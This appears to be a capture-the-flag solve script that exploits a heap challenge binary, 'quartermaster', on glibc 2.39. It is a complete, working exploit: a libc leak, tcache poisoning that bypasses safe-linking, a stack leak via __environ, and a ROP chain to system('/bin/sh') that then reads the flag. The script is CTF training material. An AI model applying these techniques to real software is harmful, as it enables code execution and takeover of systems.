#!/usr/bin/env python3
"""Overpass CTF - quartermaster (glibc 2.39)

Run from the directory containing quartermaster, libc.so.6, and
ld-linux-x86-64.so.2:
    python3 quartermaster_solve.py          # remote
    python3 quartermaster_solve.py LOCAL    # local smoke test

After the exploit, the script requests /tmp/flag and enters interactive mode.
"""

import os
from pwn import *

HOST = 'vps3.ctf.bracken.sh'
PORT = 30011

context.arch = 'amd64'
context.log_level = 'info'

LIBC_MAIN_ARENA_FD = 0x204b20
ENVIRON = 0x20bd58
MAIN_RET_BELOW_ENVIRON = 0x130
RET = 0x28a92
POP_RDI_RET = 0x10c08d
BIN_SH = 0x1cc42f
SYSTEM = 0x58750
EXIT = 0x47ba0


def start():
    if args.LOCAL:
        directory = os.getcwd()
        return process([
            os.path.join(directory, 'ld-linux-x86-64.so.2'),
            '--library-path', directory,
            os.path.join(directory, 'quartermaster'),
        ])
    return remote(HOST, PORT)


io = start()


def menu(choice):
    io.sendlineafter(b'> ', str(choice).encode())


def alloc(size):
    menu(1)
    io.sendlineafter(b'size: ', str(size).encode())


def amend(index, data):
    menu(2)
    io.sendlineafter(b'slot: ', str(index).encode())
    io.sendlineafter(b'bytes: ', str(len(data)).encode())
    io.send(data)


def show(index, count):
    menu(3)
    io.sendlineafter(b'slot: ', str(index).encode())
    io.sendlineafter(b'bytes: ', str(count).encode())
    return io.recvn(count)  # Binary-safe raw write(), not a text line


def discard(index):
    menu(4)
    io.sendlineafter(b'slot: ', str(index).encode())


# (1) Unsorted-bin libc leak. A guard chunk prevents top consolidation.
alloc(0x500)  # slot 0
alloc(0x30)   # slot 1, guard
discard(0)
unsorted_fd = u64(show(0, 8))
libc_base = unsorted_fd - LIBC_MAIN_ARENA_FD
assert libc_base & 0xfff == 0, 'libc leak not page-aligned'
log.success(f'unsorted fd:  {unsorted_fd:#x}')
log.success(f'libc base:    {libc_base:#x}')

# (2) Leak safe-linking XOR mask and bypass tcache double-free detection.
alloc(0x100)  # slot 2
discard(2)
heap_mask = u64(show(2, 8))  # chunk address >> 12, since next=NULL
log.success(f'heap XOR mask: {heap_mask:#x}')
amend(2, p64(heap_mask) + p64(0))  # Clear tcache key
# Duplicate a single tcache entry, then poison its next link.
discard(2)
environ_addr = libc_base + ENVIRON
environ_target = (environ_addr & ~0xf) - 0x20
amend(2, p64(environ_target ^ heap_mask))
alloc(0x100)  # slot 3: real heap chunk
alloc(0x100)  # slot 4: fake libc chunk next to __environ

environ_offset = environ_addr - environ_target
stack_environ = u64(show(4, environ_offset + 8)[environ_offset:environ_offset + 8])
assert (stack_environ >> 40) in range(0x7f, 0x80), 'unexpected stack leak'
log.success(f'environ ->    {stack_environ:#x}')

# This libc calls main from __libc_start_call_main (+0x2a1c8).
# The actual return saved on the stack is 0x130 bytes below environ.
saved_rip = stack_environ - MAIN_RET_BELOW_ENVIRON
stack_target = saved_rip & ~0xf  # glibc requires 16-byte aligned tcache ptr
log.success(f'main saved RIP: {saved_rip:#x}')

# (3) Reuse the legitimate heap chunk from slot 3; the original mask
# remains valid.  Do NOT reuse the freed pointer's first qword as the
# mask: after poisoning once, it encodes a stale tcache head.
discard(3)
amend(3, p64(0) + p64(0))  # Clear key, no need to preserve next
discard(3)
amend(3, p64(stack_target ^ heap_mask))
alloc(0x100)  # slot 5: real heap chunk
alloc(0x100)  # slot 6: stack at/just before saved RIP

# (4) Ret2libc: ret for 16-byte stack alignment, then system('/bin/sh').
chain = flat(
    libc_base + RET,
    libc_base + POP_RDI_RET,
    libc_base + BIN_SH,
    libc_base + SYSTEM,
    libc_base + EXIT,
    word_size=64,
)
payload = b'A' * (saved_rip - stack_target) + chain
assert len(payload) <= 0x100
amend(6, payload)
log.success('ROP written to main saved return address')

menu(5)  # Return from main into the ROP chain
io.recvuntil(b'mustered out.\n')
log.success('Triggered main() return, sending flag command')
io.sendline(b'cat /tmp/flag; cat /flag 2>/dev/null')
io.interactive()